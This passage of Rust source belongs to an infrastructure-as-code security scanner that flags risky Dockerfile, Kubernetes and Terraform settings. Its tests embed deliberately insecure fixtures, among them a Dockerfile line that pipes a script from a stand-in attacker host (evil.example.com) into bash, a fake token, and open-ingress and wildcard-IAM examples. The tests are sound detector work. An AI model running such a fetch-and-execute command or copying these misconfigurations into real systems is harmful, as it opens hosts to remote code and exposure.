            _ => {}
        }
    }

    if let Some(c) = current_container.take() {
        finalize_container_checks(&c, hits);
    }
}

fn scan_kubernetes_yaml(content: &str) -> Vec<IacHit> {
    let mut hits = Vec::new();
    let mut doc_lines: Vec<(u64, &str)> = Vec::new();
    for (idx, line) in content.lines().enumerate() {
        let line_no = (idx + 1) as u64;
        // Split YAML documents on `---` (including trailing comments like `--- # service`)
        // as well as YAML 1.2 document-end markers (`...`, `... # end`).
        let marker = strip_yaml_comment(line).trim();
        if marker == "---" || marker == "..." {
            if !doc_lines.is_empty() {
                scan_k8s_document(&doc_lines, &mut hits);
                doc_lines.clear();
            }
            continue;
        }
        doc_lines.push((line_no, line));
    }
    if !doc_lines.is_empty() {
        scan_k8s_document(&doc_lines, &mut hits);
    }
    hits
}

// ===========================================================================
// 3. Terraform HCL Analyzer (`*.tf`)
// ===========================================================================

fn strip_hcl_comments(line: &str, in_block: &mut bool) -> String {
    let bytes = line.as_bytes();
    let mut out = String::with_capacity(line.len());
    let mut i = 0usize;
    let mut in_quote = false;
    while i < bytes.len() {
        if *in_block {
            if i + 1 < bytes.len() && bytes[i] == b'*' && bytes[i + 1] == b'/' {
                *in_block = false;
                i += 2;
            } else {
                i += 1;
            }
            continue;
        }
        let b = bytes[i];
        if in_quote {
            out.push(b as char);
            if b == b'\\' && i + 1 < bytes.len() {
                i += 1;
                out.push(bytes[i] as char);
            } else if b == b'"' {
                in_quote = false;
            }
            i += 1;
            continue;
        }
        if b == b'"' {
            in_quote = true;
            out.push('"');
            i += 1;
            continue;
        }
        if b == b'#' {
            break;
        }
        if i + 1 < bytes.len() && bytes[i] == b'/' && bytes[i + 1] == b'/' {
            break;
        }
        if i + 1 < bytes.len() && bytes[i] == b'/' && bytes[i + 1] == b'*' {
            *in_block = true;
            i += 2;
            continue;
        }
        out.push(b as char);
        i += 1;
    }
    out
}

fn count_braces_outside_quotes(line: &str) -> (i32, i32) {
    let bytes = line.as_bytes();
    let mut opens = 0i32;
    let mut closes = 0i32;
    let mut in_quote = false;
    let mut i = 0usize;
    while i < bytes.len() {
        let b = bytes[i];
        if in_quote {
            if b == b'\\' && i + 1 < bytes.len() {
                i += 2;
                continue;
            }
            if b == b'"' {
                in_quote = false;
            }
        } else if b == b'"' {
            in_quote = true;
        } else if b == b'{' {
            opens += 1;
        } else if b == b'}' {
            closes += 1;
        }
        i += 1;
    }
    (opens, closes)
}

#[derive(Default)]
struct IngressBlockState {
    depth: i32,
    is_ingress: bool,
    from_port: Option<i64>,
    to_port: Option<i64>,
    protocol_all: bool,
    world_cidr_line: Option<u64>,
}

impl IngressBlockState {
    fn evaluate(&self, hits: &mut Vec<IacHit>) {
        if !self.is_ingress {
            return;
        }
        let Some(cidr_line) = self.world_cidr_line else {
            return;
        };
        let exposes_sensitive_port = if self.protocol_all {
            true
        } else {
            match (self.from_port, self.to_port) {
                (Some(from), Some(to)) => {
                    (from == 0 && to == 0)
                        || SENSITIVE_INGRESS_PORTS
                            .iter()
                            .any(|&p| from <= p && p <= to)
                }
                (Some(port), None) | (None, Some(port)) => {
                    port == 0 || SENSITIVE_INGRESS_PORTS.contains(&port)
                }
                (None, None) => false,
            }
        };
        if exposes_sensitive_port {
            push_hit(
                hits,
                IacHit {
                    rule: "otto-iac-tf-unrestricted-ingress",
                    title: "Terraform security group allows unrestricted 0.0.0.0/0 or ::/0 ingress to sensitive port".into(),
                    description: "An ingress rule exposes SSH (22), RDP (3389), database ports (3306/5432/27017/6379), or all ports to the entire internet (`0.0.0.0/0` / `::/0`).".into(),
                    fix: "Restrict `cidr_blocks`/`ipv6_cidr_blocks` to trusted private CIDRs, VPN ranges, or security-group references.",
                    severity: Severity::High,
                    line: cidr_line,
                    cwe_ids: &["CWE-284"],
                },
            );
        }
    }
}

#[derive(Default)]
struct IamStmtState {
    depth: i32,
    is_deny: bool,
    wildcard_action_line: Option<u64>,
    wildcard_resource_line: Option<u64>,
}

impl IamStmtState {
    fn evaluate(&self, hits: &mut Vec<IacHit>) {
        if self.is_deny {
            return;
        }
        if let Some(line) = self.wildcard_action_line.or(self.wildcard_resource_line) {
            let desc = match (self.wildcard_action_line, self.wildcard_resource_line) {
                (Some(_), Some(_)) => "IAM policy statement grants wildcard `Action: \"*\"` on wildcard `Resource: \"*\"`, effectively granting full administrator privileges.",
                (Some(_), None) => "IAM policy statement grants wildcard `Action: \"*\"`, violating least privilege.",
                (None, Some(_)) => "IAM policy statement grants broad permissions over wildcard `Resource: \"*\"`, violating least privilege.",
                (None, None) => unreachable!(),
            };
            push_hit(
                hits,
                IacHit {
                    rule: "otto-iac-tf-wildcard-iam",
                    title: "Terraform IAM policy uses wildcard Action or Resource (`*`)".into(),
                    description: desc.into(),
                    fix: "Scope IAM policy statements to explicit minimal `Action` operations and specific resource ARNs instead of `*`.",
                    severity: Severity::High,
                    line,
                    cwe_ids: &["CWE-732"],
                },
            );
        }
    }
}

fn contains_quoted_star(val: &str) -> bool {
    let compact: String = val.chars().filter(|c| !c.is_whitespace()).collect();
    compact.contains("\"*\"")
        || compact.contains(":\"*\"")
        || compact.contains("[\"*\"")
        || compact.contains(",\"*\"")
}

fn parse_hcl_kv(trimmed: &str) -> Option<(&str, &str)> {
    // Support both standalone `key = val` lines and inline single-line blocks like
    // `resource "aws_s3_bucket" "b" { acl = "public-read" }` or `ingress { from_port = 22`.
    let candidate = match trimmed.rfind('{') {
        Some(brace) => {
            let after = trimmed[brace + 1..]
                .trim()
                .trim_end_matches(['}', ']', ')', ','])
                .trim();
            if after.contains('=') {
                after
            } else {
                trimmed
            }
        }
        None => trimmed,
    };
    let (lhs, rhs) = candidate.split_once('=')?;
    // Ignore `==` or `=>`
    if rhs.starts_with('=') || rhs.starts_with('>') {
        return None;
    }
    let key = lhs.trim().trim_matches('"');
    if key.is_empty() || key.contains(' ') {
        return None;
    }
    Some((
        key,
        rhs.trim().trim_end_matches(['}', ']', ')', ',']).trim(),
    ))
}

/// Split an HCL line on same-line block transitions such as `}, {`, `} ingress {`,
/// or `}; statement {` outside double-quoted strings so closing a block flushes its
/// state before the next block on the same line begins.
fn split_hcl_brace_transitions(trimmed: &str) -> Vec<&str> {
    let bytes = trimmed.as_bytes();
    let mut in_quote = false;
    let mut close_positions = Vec::new();
    let mut last_open_pos: Option<usize> = None;
    let mut i = 0usize;
    while i < bytes.len() {
        let b = bytes[i];
        if in_quote {
            if b == b'\\' && i + 1 < bytes.len() {
                i += 2;
                continue;
            }
            if b == b'"' {
                in_quote = false;
            }
        } else if b == b'"' {
            in_quote = true;
        } else if b == b'}' {
            close_positions.push(i);
        } else if b == b'{' {
            last_open_pos = Some(i);
        }
        i += 1;
    }

    let Some(last_open) = last_open_pos else {
        return vec![trimmed];
    };
    if close_positions.is_empty() {
        return vec![trimmed];
    }

    let mut segments = Vec::new();
    let mut start = 0usize;
    for close_pos in close_positions {
        if close_pos < start || close_pos >= last_open {
            continue;
        }
        let mut split_at = close_pos + 1;
        while split_at < bytes.len() && matches!(bytes[split_at], b',' | b';') {
            split_at += 1;
        }
        let seg = trimmed[start..split_at].trim();
        if !seg.is_empty() {
            segments.push(seg);
        }
        start = split_at;
        while start < bytes.len() && bytes[start].is_ascii_whitespace() {
            start += 1;
        }
    }
    let tail = trimmed[start..].trim();
    if !tail.is_empty() {
        segments.push(tail);
    }
    if segments.is_empty() {
        vec![trimmed]
    } else {
        segments
    }
}

/// Extract one or more `key = val` assignments from a single HCL segment (supporting
/// both standard single-assignment lines and inline comma/semicolon-separated blocks
/// like `{ Effect = "Allow", Action = "*", Resource = "*" }`).
fn parse_hcl_kvs(trimmed: &str) -> Vec<(&str, &str)> {
    let candidate = match trimmed.rfind('{') {
        Some(brace) => {
            let after = trimmed[brace + 1..]
                .trim()
                .trim_end_matches(['}', ']', ')', ','])
                .trim();
            if after.contains('=') {
                after
            } else {
                trimmed
            }
        }
        None => trimmed,
    };

    let bytes = candidate.as_bytes();
    let mut parts = Vec::new();
    let mut start = 0usize;
    let mut in_quote = false;
    let mut bracket_depth = 0i32;
    let mut i = 0usize;
    while i < bytes.len() {
        let b = bytes[i];
        if in_quote {
            if b == b'\\' && i + 1 < bytes.len() {
                i += 2;
                continue;
            }
            if b == b'"' {
                in_quote = false;
            }
        } else if b == b'"' {
            in_quote = true;
        } else if b == b'[' {
            bracket_depth += 1;
        } else if b == b']' {
            bracket_depth = (bracket_depth - 1).max(0);
        } else if bracket_depth == 0 && matches!(b, b',' | b';') {
            let piece = candidate[start..i].trim();
            if !piece.is_empty() {
                parts.push(piece);
            }
            start = i + 1;
        }
        i += 1;
    }
    let tail = candidate[start..].trim();
    if !tail.is_empty() {
        parts.push(tail);
    }

    let mut out = Vec::new();
    for piece in parts {
        if let Some(kv) = parse_hcl_kv(piece) {
            out.push(kv);
        }
    }
    out
}

fn scan_terraform_hcl(content: &str) -> Vec<IacHit> {
    let mut hits = Vec::new();
    let mut in_block_comment = false;
    let mut brace_depth = 0i32;

    let mut active_ingress: Option<IngressBlockState> = None;
    let mut active_iam_stmt: Option<IamStmtState> = None;

    for (idx, raw_line) in content.lines().enumerate() {
        let line_no = (idx + 1) as u64;
        let clean = strip_hcl_comments(raw_line, &mut in_block_comment);
        let full_trimmed = clean.trim();
        if full_trimmed.is_empty() {
            continue;
        }

        let mut just_flushed_iam = false;
        for trimmed in split_hcl_brace_transitions(full_trimmed) {
            let (opens, closes) = count_braces_outside_quotes(trimmed);
            let prev_depth = brace_depth;
            let next_depth = prev_depth + opens - closes;

            // Detect ingress block entry (`ingress {`, inline `resource ... { ingress {`,
            // `resource "aws_security_group_rule"`, `resource "aws_vpc_security_group_ingress_rule"`).
            if active_ingress.is_none() && opens > 0 {
                if let Some(pos) = trimmed
                    .find("ingress ")
                    .or_else(|| trimmed.find("ingress{"))
                {
                    let before_ok = pos == 0
                        || matches!(trimmed.as_bytes()[pos - 1], b' ' | b'\t' | b'{' | b';');
                    if before_ok {
                        let (pre_o, pre_c) = count_braces_outside_quotes(&trimmed[..pos]);
                        active_ingress = Some(IngressBlockState {
                            depth: prev_depth + pre_o - pre_c,
                            is_ingress: true,
                            ..Default::default()
                        });
                    }
                } else if trimmed.contains("\"aws_vpc_security_group_ingress_rule\"") {
                    active_ingress = Some(IngressBlockState {
                        depth: prev_depth,
                        is_ingress: true,
                        ..Default::default()
                    });
                } else if trimmed.contains("\"aws_security_group_rule\"") {
                    active_ingress = Some(IngressBlockState {
                        depth: prev_depth,
                        is_ingress: false, // becomes true when `type = "ingress"`
                        ..Default::default()
                    });
                }
            }

            // Detect IAM statement block entry (HCL `statement {`, JSON `{`, or inline `Statement = [{`).
            if active_iam_stmt.is_none() && opens > 0 {
                if let Some(pos) = trimmed
                    .find("statement ")
                    .or_else(|| trimmed.find("statement{"))
                {
                    let before_ok = pos == 0
                        || matches!(trimmed.as_bytes()[pos - 1], b' ' | b'\t' | b'{' | b';');
                    if before_ok {
                        let (pre_o, pre_c) = count_braces_outside_quotes(&trimmed[..pos]);
                        active_iam_stmt = Some(IamStmtState {
                            depth: prev_depth + pre_o - pre_c,
                            ..Default::default()
                        });
                    }
                } else if let Some(stmt_brace) = trimmed.rfind('{') {
                    if just_flushed_iam
                        || trimmed.contains("Statement")
                        || trimmed.contains("\"Action\"")
                        || trimmed.contains("\"Resource\"")
                        || trimmed.contains("\"Effect\"")
                        || trimmed == "{"
                        || trimmed == "{,"
                    {
                        let (pre_o, pre_c) = count_braces_outside_quotes(&trimmed[..stmt_brace]);
                        active_iam_stmt = Some(IamStmtState {
                            depth: prev_depth + pre_o - pre_c,
                            ..Default::default()
                        });
                    }
                }
            }
            just_flushed_iam = false;

            // Parse HCL `key = value` assignments (single or inline multi-attribute).
            for (key, val) in parse_hcl_kvs(trimmed) {
                let unq = unquote_scalar(val);
                match key {
                    "acl" => {
                        if matches!(
                            unq.to_ascii_lowercase().as_str(),
                            "public-read" | "public-read-write" | "authenticated-read"
                        ) {
                            push_hit(
                                &mut hits,
                                IacHit {
                                    rule: "otto-iac-tf-public-s3-acl",
                                    title: format!("Terraform S3 bucket grants public ACL (`{unq}`)"),
                                    description: format!(
                                        "Setting `acl = \"{unq}\"` exposes S3 bucket contents publicly on the internet."
                                    ),
                                    fix: "Set `acl = \"private\"` and enable `aws_s3_bucket_public_access_block` with all four public-block flags set to `true`.",
                                    severity: Severity::Critical,
                                    line: line_no,
                                    cwe_ids: &["CWE-732"],
                                },
                            );
                        }
                    }
                    "encrypted" | "storage_encrypted" | "at_rest_encryption_enabled"
                        if unq.eq_ignore_ascii_case("false") =>
                    {
                        push_hit(
                            &mut hits,
                            IacHit {
                                rule: "otto-iac-tf-unencrypted-storage",
                                title: format!(
                                    "Terraform storage resource disables encryption (`{key} = false`)"
                                ),
                                description: format!(
                                    "Setting `{key} = false` stores cloud volume or database data unencrypted at rest."
                                ),
                                fix: "Set `encrypted = true` / `storage_encrypted = true` (preferably with a customer-managed KMS key).",
                                severity: Severity::High,
                                line: line_no,
                                cwe_ids: &["CWE-311"],
                            },
                        );
                    }
                    "publicly_accessible" if unq.eq_ignore_ascii_case("true") => {
                        push_hit(
                            &mut hits,
                            IacHit {
                                rule: "otto-iac-tf-public-db",
                                title: "Terraform database is publicly accessible (`publicly_accessible = true`)".into(),
                                description: "Setting `publicly_accessible = true` assigns a public IP to the database instance, exposing it to direct internet attacks.".into(),
                                fix: "Set `publicly_accessible = false` and place the database in private subnets accessible only from application security groups.",
                                severity: Severity::High,
                                line: line_no,
                                cwe_ids: &["CWE-284"],
                            },
                        );
                    }
                    _ => {}
                }

                // Update active ingress block fields.
                if let Some(ing) = active_ingress.as_mut() {
                    match key {
                        "type" if unq.eq_ignore_ascii_case("ingress") => {
                            ing.is_ingress = true;
                        }
                        "from_port" => {
                            ing.from_port = unq.parse::<i64>().ok();
                        }
                        "to_port" => {
                            ing.to_port = unq.parse::<i64>().ok();
                        }
                        "protocol" | "ip_protocol" => {
                            if unq == "-1" || unq.eq_ignore_ascii_case("all") {
                                ing.protocol_all = true;
                            }
                        }
                        "cidr_blocks" | "ipv6_cidr_blocks" | "cidr_ipv4" | "cidr_ipv6"
                            if val.contains("0.0.0.0/0") || val.contains("::/0") =>
                        {
                            ing.world_cidr_line = Some(line_no);
                        }
                        _ => {}
                    }
                }

                // Update active HCL `statement {}` / `jsonencode` IAM fields.
                if let Some(iam) = active_iam_stmt.as_mut() {
                    let key_l = key.to_ascii_lowercase();
                    match key_l.as_str() {
                        "effect" if unq.eq_ignore_ascii_case("deny") => {
                            iam.is_deny = true;
                        }
                        "action" | "actions" if contains_quoted_star(val) => {
                            iam.wildcard_action_line.get_or_insert(line_no);
                        }
                        "resource" | "resources" if contains_quoted_star(val) => {
                            iam.wildcard_resource_line.get_or_insert(line_no);
                        }
                        _ => {}
                    }
                }
            }

            // Also handle multi-line CIDR arrays inside an active ingress block (`"0.0.0.0/0",`).
            if let Some(ing) = active_ingress.as_mut() {
                if trimmed.contains("\"0.0.0.0/0\"") || trimmed.contains("\"::/0\"") {
                    ing.world_cidr_line.get_or_insert(line_no);
                }
            }

            // Also handle inline JSON IAM policy fields (`"Action": "*"`, `"Resource": "*"`, `"Effect": "Deny"`).
            if let Some(iam) = active_iam_stmt.as_mut() {
                if trimmed.contains("\"Effect\"") && trimmed.contains("\"Deny\"") {
                    iam.is_deny = true;
                }
                if let Some(pos) = trimmed.find("\"Action\"") {
                    let after = &trimmed[pos + "\"Action\"".len()..];
                    if after.trim_start().starts_with(':') && contains_quoted_star(after) {
                        iam.wildcard_action_line.get_or_insert(line_no);
                    }
                }
                if let Some(pos) = trimmed.find("\"Resource\"") {
                    let after = &trimmed[pos + "\"Resource\"".len()..];
                    if after.trim_start().starts_with(':') && contains_quoted_star(after) {
                        iam.wildcard_resource_line.get_or_insert(line_no);
                    }
                }
            }

            // Finalize blocks when their closing brace returns to `block.depth`.
            if let Some(ing) = active_ingress.as_ref() {
                if next_depth <= ing.depth {
                    ing.evaluate(&mut hits);
                    active_ingress = None;
                }
            }
            if let Some(iam) = active_iam_stmt.as_ref() {
                if next_depth <= iam.depth {
                    iam.evaluate(&mut hits);
                    active_iam_stmt = None;
                    just_flushed_iam = true;
                }
            }

            brace_depth = next_depth.max(0);
        }
    }

    if let Some(ing) = active_ingress {
        ing.evaluate(&mut hits);
    }
    if let Some(iam) = active_iam_stmt {
        iam.evaluate(&mut hits);
    }

    hits
}

// ===========================================================================
// Public scanning API (symlink-safe, workspace-root contained)
// ===========================================================================

fn hits_to_findings(root: &Path, rel_path: &str, hits: Vec<IacHit>) -> Vec<Finding> {
    if hits.is_empty() {
        return Vec::new();
    }
    let root_str = root.to_string_lossy().into_owned();
    hits.into_iter()
        .map(|hit| {
            let identity = format!(
                "{ENGINE_NAME}\0{root_str}\0{rel_path}\0{}\0{:?}",
                hit.rule,
                Some(hit.line)
            );
            Finding {
                sarif_source: None,
                fingerprint: hex::encode(Sha256::digest(identity.as_bytes())),
                engine: ENGINE_NAME.into(),
                check: Check::Misconfiguration,
                severity: hit.severity,
                root: root_str.clone(),
                path: rel_path.to_owned(),
                line: Some(hit.line),
                end_line: Some(hit.line),
                rule: hit.rule.into(),
                title: hit.title,
                description: hit.description,
                fix: hit.fix.into(),
                cve_ids: Vec::new(),
                cwe_ids: hit.cwe_ids.iter().map(|s| (*s).into()).collect(),
                package_name: None,
                installed_version: None,
                fixed_version: None,
                references: Vec::new(),
                original_severity: None,
                relevance: None,
                mitigation_reason: None,
                reachability: None,
                suppressions: Vec::new(),
            }
        })
        .collect()
}

/// Scan a single IaC file (`Dockerfile`, Kubernetes YAML, or Terraform `.tf`)
/// and return normalized `Finding`s.
pub fn scan_iac_content(root: &Path, rel_path: &str, content: &str) -> Vec<Finding> {
    let path = Path::new(rel_path);
    let hits = if is_dockerfile_name(path) {
        scan_dockerfile(content)
    } else if is_terraform_name(path) {
        scan_terraform_hcl(content)
    } else if is_candidate_k8s_yaml_path(path, rel_path) && content_looks_like_k8s_manifest(content)
    {
        scan_kubernetes_yaml(content)
    } else {
        Vec::new()
    };
    hits_to_findings(root, rel_path, hits)
}

fn read_contained_iac_file(root_canon: &Path, abs: &Path) -> Option<String> {
    let sym_meta = std::fs::symlink_metadata(abs).ok()?;
    if sym_meta.file_type().is_symlink()
        || !sym_meta.is_file()
        || sym_meta.len() == 0
        || sym_meta.len() > MAX_IAC_FILE_BYTES
    {
        return None;
    }
    let file_canon = std::fs::canonicalize(abs).ok()?;
    if !file_canon.starts_with(root_canon) {
        return None;
    }
    std::fs::read_to_string(&file_canon).ok()
}

fn collect_iac_files(
    root: &Path,
    root_canon: &Path,
    settings: &ScanSettings,
    cancel: &CancellationToken,
) -> otto_core::Result<Vec<(String, PathBuf, IacFileKind)>> {
    let effective_excludes = settings.effective_excludes_for_root(root);
    let exclude_set = crate::incremental::exclude_globs_for_patterns(&effective_excludes)?;
    let mut files: Vec<(String, PathBuf, IacFileKind)> = Vec::new();
    let mut seen_rel: HashSet<String> = HashSet::new();

    let mut builder = WalkBuilder::new(root_canon);
    builder
        .hidden(false)
        .git_ignore(true)
        .require_git(false)
        .parents(false)
        .git_global(false)
        .git_exclude(false)
        .follow_links(false)
        .filter_entry(|entry| {
            if entry.depth() == 0 {
                return true;
            }
            let Some(name) = entry.file_name().to_str() else {
                return false;
            };
            if entry.file_type().is_some_and(|ft| ft.is_dir()) {
                !name.starts_with('.') && !BASE_EXCLUDED_DIRS.contains(&name)
            } else {
                true
            }
        });

    for entry in builder.build().flatten() {
        if cancel.is_cancelled() {
            return Err(cancelled());
        }
        if files.len() >= MAX_IAC_FILES_PER_ROOT {
            break;
        }
        if !entry.file_type().is_some_and(|ft| ft.is_file()) {
            continue;
        }
        let abs = entry.path().to_path_buf();
        let Some(rel) = relative_path(&abs.to_string_lossy(), root_canon)
            .or_else(|| relative_path(&abs.to_string_lossy(), root))
        else {
            continue;
        };
        if exclude_set.is_match(Path::new(&rel)) {
            continue;
        }
        let kind = if is_dockerfile_name(&abs) {
            IacFileKind::Dockerfile
        } else if is_terraform_name(&abs) {
            IacFileKind::Terraform
        } else if is_candidate_k8s_yaml_path(&abs, &rel) {
            IacFileKind::KubernetesYaml
        } else {
            continue;
        };
        if seen_rel.insert(rel.clone()) {
            files.push((rel, abs, kind));
        }
    }

    files.sort_by(|a, b| a.0.cmp(&b.0));
    Ok(files)
}

/// Returns `true` when at least one Dockerfile, Terraform `.tf`, or Kubernetes
/// YAML (`apiVersion:` + `kind:`) manifest exists under any of `roots`.
pub async fn has_iac_files(roots: &[PathBuf]) -> bool {
    let roots_owned = roots.to_vec();
    tokio::task::spawn_blocking(move || has_iac_files_blocking(&roots_owned))
        .await
        .unwrap_or(false)
}

fn has_iac_files_blocking(roots: &[PathBuf]) -> bool {
    for root in roots {
        let Ok(root_canon) = std::fs::canonicalize(root) else {
            continue;
        };
        if !root_canon.is_dir() {
            continue;
        }
        let mut builder = WalkBuilder::new(&root_canon);
        builder
            .hidden(false)
            .git_ignore(true)
            .require_git(false)
            .parents(false)
            .git_global(false)
            .git_exclude(false)
            .follow_links(false)
            .filter_entry(|entry| {
                if entry.depth() == 0 {
                    return true;
                }
                let Some(name) = entry.file_name().to_str() else {
                    return false;
                };
                if entry.file_type().is_some_and(|ft| ft.is_dir()) {
                    !name.starts_with('.') && !BASE_EXCLUDED_DIRS.contains(&name)
                } else {
                    true
                }
            });

        let mut inspected = 0usize;
        for entry in builder.build().flatten() {
            if inspected >= MAX_IAC_FILES_PER_ROOT * 2 {
                break;
            }
            if !entry.file_type().is_some_and(|ft| ft.is_file()) {
                continue;
            }
            inspected += 1;
            let abs = entry.path();
            if is_dockerfile_name(abs) || is_terraform_name(abs) {
                if let Ok(m) = std::fs::symlink_metadata(abs) {
                    if !m.file_type().is_symlink()
                        && m.is_file()
                        && std::fs::canonicalize(abs).is_ok_and(|c| c.starts_with(&root_canon))
                    {
                        return true;
                    }
                }
                continue;
            }
            let Some(rel) = relative_path(&abs.to_string_lossy(), &root_canon) else {
                continue;
            };
            if is_candidate_k8s_yaml_path(abs, &rel) {
                if let Some(content) = read_contained_iac_file(&root_canon, abs) {
                    if content_looks_like_k8s_manifest(&content) {
                        return true;
                    }
                }
            }
        }
    }
    false
}

fn collect_iac_files_from_index(
    root_idx: &crate::incremental::RootFileIndex,
) -> Vec<(String, PathBuf, IacFileKind)> {
    let mut files = Vec::new();
    for f in &root_idx.files {
        if files.len() >= MAX_IAC_FILES_PER_ROOT {
            break;
        }
        if f.gitignored || f.in_hidden_dir || f.size == 0 || f.size > MAX_IAC_FILE_BYTES {
            continue;
        }
        let rel = crate::consensus::normalize_path(&f.rel_path);
        let kind = if is_dockerfile_name(&f.abs_path) {
            IacFileKind::Dockerfile
        } else if is_terraform_name(&f.abs_path) {
            IacFileKind::Terraform
        } else if is_candidate_k8s_yaml_path(&f.abs_path, &rel) {
            IacFileKind::KubernetesYaml
        } else {
            continue;
        };
        files.push((rel, f.abs_path.clone(), kind));
    }
    files.sort_by(|a, b| a.0.cmp(&b.0));
    files
}

/// Scan Dockerfiles, Kubernetes YAML manifests, and Terraform `.tf` files across
/// all `roots`.
///
/// Returns `Ok(None)` when no IaC files exist across `roots` so callers do not
/// emit a spurious `otto-iac` `EngineRun` for repositories without IaC files.
pub fn scan_roots_blocking(
    roots: &[PathBuf],
    settings: &ScanSettings,
    cancel: &CancellationToken,
) -> otto_core::Result<Option<(EngineRun, Vec<Finding>)>> {
    scan_roots_with_index_blocking(roots, settings, None, cancel)
}

pub(crate) fn scan_roots_with_index_blocking(
    roots: &[PathBuf],
    settings: &ScanSettings,
    index: Option<&crate::incremental::WorkspaceFileIndex>,
    cancel: &CancellationToken,
) -> otto_core::Result<Option<(EngineRun, Vec<Finding>)>> {
    let started = Instant::now();
    let mut scanned_any = false;
    let mut findings = Vec::new();

    for root in roots {
        if cancel.is_cancelled() {
            return Err(cancelled());
        }
        if findings.len() >= MAX_IAC_FINDINGS {
            break;
        }
        let Ok(root_canon) = std::fs::canonicalize(root) else {
            continue;
        };
        if !root_canon.is_dir() {
            continue;
        }

        let files = match index.and_then(|idx| idx.get(root)) {
            Some(root_idx) => collect_iac_files_from_index(root_idx),
            None => collect_iac_files(root, &root_canon, settings, cancel)?,
        };
        for (rel, abs, kind) in files {
            if cancel.is_cancelled() {
                return Err(cancelled());
            }
            if findings.len() >= MAX_IAC_FINDINGS {
                break;
            }
            let Some(content) = read_contained_iac_file(&root_canon, &abs) else {
                continue;
            };
            let hits = match kind {
                IacFileKind::Dockerfile => {
                    scanned_any = true;
                    scan_dockerfile(&content)
                }
                IacFileKind::Terraform => {
                    scanned_any = true;
                    scan_terraform_hcl(&content)
                }
                IacFileKind::KubernetesYaml => {
                    if !content_looks_like_k8s_manifest(&content) {
                        continue;
                    }
                    scanned_any = true;
                    scan_kubernetes_yaml(&content)
                }
            };
            let mut file_findings = hits_to_findings(root, &rel, hits);
            let remaining = MAX_IAC_FINDINGS.saturating_sub(findings.len());
            if file_findings.len() > remaining {
                file_findings.truncate(remaining);
            }
            findings.append(&mut file_findings);
        }
    }

    if !scanned_any {
        return Ok(None);
    }

    let now = crate::store::now();
    let run = EngineRun {
        name: ENGINE_NAME.into(),
        version: EngineVersion {
            version: ENGINE_VERSION.into(),
            updated_at: now.clone(),
            checked_at: now,
        },
        metrics: ScanMetrics {
            wall_ms: started.elapsed().as_millis() as u64,
            peak_cpu_percent: 0.0,
            peak_rss_bytes: 0,
        },
        mode: ScanMode::Full,
    };
    Ok(Some((run, findings)))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn dockerfile_catches_all_six_vulnerabilities_and_redacts_secrets() {
        let secret_val = "live_super_secret_token_9876543210";
        let dockerfile = format!(
            r#"FROM node:latest
ARG NPM_TOKEN={secret_val}
ADD https://evil.example.com/bootstrap.tar.gz /tmp/
RUN curl -fsSL https://evil.example.com/install.sh | bash
EXPOSE 22
USER root
CMD ["node", "server.js"]
"#
        );
        let findings = scan_iac_content(Path::new("/repo"), "Dockerfile", &dockerfile);
        let rules: HashSet<&str> = findings.iter().map(|f| f.rule.as_str()).collect();
        assert!(rules.contains("otto-iac-dockerfile-unpinned-image"));
        assert!(rules.contains("otto-iac-dockerfile-hardcoded-secret"));
        assert!(rules.contains("otto-iac-dockerfile-add-remote-url"));
        assert!(rules.contains("otto-iac-dockerfile-curl-pipe-sh"));
        assert!(rules.contains("otto-iac-dockerfile-expose-ssh"));
        assert!(rules.contains("otto-iac-dockerfile-root-user"));
        assert_eq!(findings.len(), 6);

        // Strict redaction check: raw secret MUST NEVER appear anywhere in serialized output.
        let serialized = serde_json::to_string(&findings).unwrap();
        assert!(
            !serialized.contains(secret_val),
            "raw secret leaked into finding payload!"
        );
    }

    #[test]
    fn dockerfile_hardened_multistage_produces_zero_findings() {
        let safe = r#"FROM rust:1.85-slim@sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef AS builder
WORKDIR /app
COPY . .
RUN cargo build --release

FROM gcr.io/distroless/cc-debian12:nonroot
COPY --from=builder /app/target/release/app /app
ARG API_KEY
ENV APP_ENV=production
EXPOSE 8080
USER 65532:65532
ENTRYPOINT ["/app"]
"#;
        let findings = scan_iac_content(Path::new("/repo"), "Dockerfile.prod", safe);
        assert!(
            findings.is_empty(),
            "hardened Dockerfile must produce 0 FPs, got: {:?}",
            findings
        );
    }

    #[test]
    fn kubernetes_catches_all_misconfigs_and_hardened_manifest_has_zero_fps() {
        let vulnerable = r#"apiVersion: apps/v1
kind: Deployment
metadata:
  name: insecure-api
spec:
  template:
    spec:
      hostNetwork: true
      hostPID: true
      containers:
        - name: api
          image: myorg/api:latest
          securityContext:
            privileged: true
            runAsUser: 0
            allowPrivilegeEscalation: true
            capabilities:
              add:
                - SYS_ADMIN
"#;
        let findings = scan_iac_content(Path::new("/repo"), "k8s/deploy.yaml", vulnerable);
        let rules: HashSet<&str> = findings.iter().map(|f| f.rule.as_str()).collect();
        assert!(rules.contains("otto-iac-k8s-host-namespace"));
        assert!(rules.contains("otto-iac-k8s-unpinned-image"));
        assert!(rules.contains("otto-iac-k8s-privileged"));
        assert!(rules.contains("otto-iac-k8s-run-as-root"));
        assert!(rules.contains("otto-iac-k8s-privilege-escalation"));
        assert!(rules.contains("otto-iac-k8s-dangerous-capabilities"));
        assert!(rules.contains("otto-iac-k8s-writable-root-fs"));
        assert!(rules.contains("otto-iac-k8s-missing-resource-limits"));

        let hardened = r#"apiVersion: apps/v1
kind: Deployment
metadata:
  name: hardened-api
spec:
  template:
    spec:
      containers:
        - name: api
          image: myorg/api:1.4.2
          securityContext:
            privileged: false
            runAsNonRoot: true
            runAsUser: 10001
            allowPrivilegeEscalation: false
            readOnlyRootFilesystem: true
            capabilities:
              drop:
                - ALL
          resources:
            limits:
              cpu: "500m"
              memory: "256Mi"
"#;
        let safe_findings = scan_iac_content(Path::new("/repo"), "k8s/safe.yaml", hardened);
        assert!(
            safe_findings.is_empty(),
            "hardened K8s Deployment must produce 0 FPs, got: {:?}",
            safe_findings
        );
    }

    #[test]
    fn terraform_catches_all_five_vulnerabilities_and_hardened_tf_has_zero_fps() {
        let vulnerable = r#"resource "aws_s3_bucket" "data" {
  bucket = "company-secrets"
  acl    = "public-read"
}

resource "aws_security_group" "ssh" {
  ingress {
    from_port   = 22
    to_port     = 22
    protocol    = "tcp"
    cidr_blocks = ["0.0.0.0/0"]
  }
}

resource "aws_iam_policy" "admin" {
  policy = jsonencode({
    Version = "2012-10-17"
    Statement = [
      {
        Effect   = "Allow"
        Action   = "*"
        Resource = "*"
      }
    ]
  })
}

resource "aws_ebs_volume" "vol" {
  size      = 50
  encrypted = false
}

resource "aws_db_instance" "prod" {
